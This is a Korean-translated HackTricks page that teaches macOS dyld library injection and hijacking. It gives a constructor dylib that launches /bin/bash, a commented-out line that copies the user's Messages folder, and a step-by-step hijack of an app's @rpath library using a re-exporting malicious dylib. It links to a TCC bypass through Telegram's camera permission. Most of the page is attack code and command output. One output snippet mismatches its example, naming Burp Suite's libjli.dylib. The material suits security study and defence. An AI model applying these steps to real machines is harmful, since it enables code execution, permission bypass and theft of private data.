# <span class="translation-source-anchor" id="macos-dyld-hijacking--dyld_insert_libraries"></span>macOS Dyld 하이재킹 및 DYLD_INSERT_LIBRARIES

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="dyld_insert_libraries-basic-example"></span>DYLD_INSERT_LIBRARIES 기본 예제

셸을 실행할 **주입할 라이브러리** :

```c
// gcc -dynamiclib -o inject.dylib inject.c

#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
__attribute__((constructor))

void myconstructor(int argc, const char **argv)
{
    syslog(LOG_ERR, "[+] dylib injected in %s\n", argv[0]);
    printf("[+] dylib injected in %s\n", argv[0]);
    execv("/bin/bash", 0);
    //system("cp -r ~/Library/Messages/ /tmp/Messages/");
}
```

공격 대상 바이너리:

```c
// gcc hello.c -o hello
#include <stdio.h>

int main()
{
    printf("Hello, World!\n");
    return 0;
}
```

Injection:

```bash
DYLD_INSERT_LIBRARIES=inject.dylib ./hello
```

## <span class="translation-source-anchor" id="dyld-hijacking-example"></span>Dyld 하이재킹 예제

대상 취약 바이너리는 `/Applications/VulnDyld.app/Contents/Resources/lib/binary`입니다.

{{#tabs}}
{{#tab name="entitlements"}}

<pre class="language-bash" data-overflow="wrap"><code class="lang-bash">codesign -dv --entitlements :- "/Applications/VulnDyld.app/Contents/Resources/lib/binary"
<strong>[...]com.apple.security.cs.disable-library-validation[...]
</strong></code></pre>

{{#endtab}}

{{#tab name="LC_RPATH"}}

```bash
# Check where are the @rpath locations
otool -l "/Applications/VulnDyld.app/Contents/Resources/lib/binary" | grep LC_RPATH -A 2
          cmd LC_RPATH
      cmdsize 32
         path @loader_path/. (offset 12)
--
          cmd LC_RPATH
      cmdsize 32
         path @loader_path/../lib2 (offset 12)
```

{{#endtab}}

{{#tab name="@rpath"}}

```bash
# Check libraries loaded using @rpath and the versions used
otool -l "/Applications/VulnDyld.app/Contents/Resources/lib/binary" | grep "@rpath" -A 3
         name @rpath/lib.dylib (offset 24)
   time stamp 2 Thu Jan  1 01:00:02 1970
      current version 1.0.0
compatibility version 1.0.0
# Check the versions
```

{{#endtab}}
{{#endtabs}}

앞서 확인한 정보를 통해 **로드된 라이브러리의 서명을 확인하지 않으며** , 다음 위치에서 라이브러리를 **로드하려고 한다는 것**을 알 수 있습니다:

- `/Applications/VulnDyld.app/Contents/Resources/lib/lib.dylib`
- `/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib`

하지만 첫 번째 항목은 존재하지 않습니다:

```bash
pwd
/Applications/VulnDyld.app

find ./ -name lib.dylib
./Contents/Resources/lib2/lib.dylib
```

따라서 이를 하이재킹할 수 있습니다! 임의의 코드를 **실행하고, 합법적인 라이브러리를 재내보내 같은 기능을 제공하는** 라이브러리를 만드세요. 그리고 예상되는 버전으로 컴파일해야 합니다:

```objectivec:lib.m
#import <Foundation/Foundation.h>

__attribute__((constructor))
void custom(int argc, const char **argv) {
    NSLog(@"[+] dylib hijacked in %s", argv[0]);
}
```

컴파일하세요:

```bash
gcc -dynamiclib -current_version 1.0 -compatibility_version 1.0 -framework Foundation /tmp/lib.m -Wl,-reexport_library,"/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib" -o "/tmp/lib.dylib"
# Note the versions and the reexport
```

라이브러리에 생성된 재내보내기 경로는 로더를 기준으로 하는 상대 경로입니다. 이를 내보낼 라이브러리의 절대 경로로 변경하세요:

```bash
#Check relative
otool -l /tmp/lib.dylib| grep REEXPORT -A 2
         cmd LC_REEXPORT_DYLIB
         cmdsize 48
         name @rpath/libjli.dylib (offset 24)

#Change the location of the library absolute to absolute path
install_name_tool -change @rpath/lib.dylib "/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib" /tmp/lib.dylib

# Check again
otool -l /tmp/lib.dylib| grep REEXPORT -A 2
          cmd LC_REEXPORT_DYLIB
      cmdsize 128
         name /Applications/Burp Suite Professional.app/Contents/Resources/jre.bundle/Contents/Home/lib/libjli.dylib (offset 24)
```

마지막으로 **하이재킹된 위치**에 복사하기만 하면 됩니다:

```bash
cp lib.dylib "/Applications/VulnDyld.app/Contents/Resources/lib/lib.dylib"
```

그런 다음 바이너리를 **실행**하고 **라이브러리가 로드되었는지** 확인하세요:

<pre class="language-context"><code class="lang-context">"/Applications/VulnDyld.app/Contents/Resources/lib/binary"
<strong>2023-05-15 15:20:36.677 binary[78809:21797902] [+] dylib hijacked in /Applications/VulnDyld.app/Contents/Resources/lib/binary
</strong>Usage: [...]
</code></pre>

> [!TIP]
> Telegram의 카메라 권한을 악용하기 위해 이 취약점을 이용하는 방법에 관한 훌륭한 글은 [https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)에서 확인할 수 있습니다 <sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="bigger-scale"></span>더 큰 규모로

예상치 못한 바이너리에 라이브러리를 주입하려는 경우, 이벤트 메시지를 확인해 프로세스에 라이브러리가 로드되는 시점을 알아볼 수 있습니다(이 경우 printf와 `/bin/bash` 실행을 제거하세요).

```bash
sudo log stream --style syslog --predicate 'eventMessage CONTAINS[c] "[+] dylib"'
```

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [CVE-2023-26818 - macOS에서 Telegram을 이용해 TCC 우회하기](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)

{{#include ../../../../banners/hacktricks-training.md}}
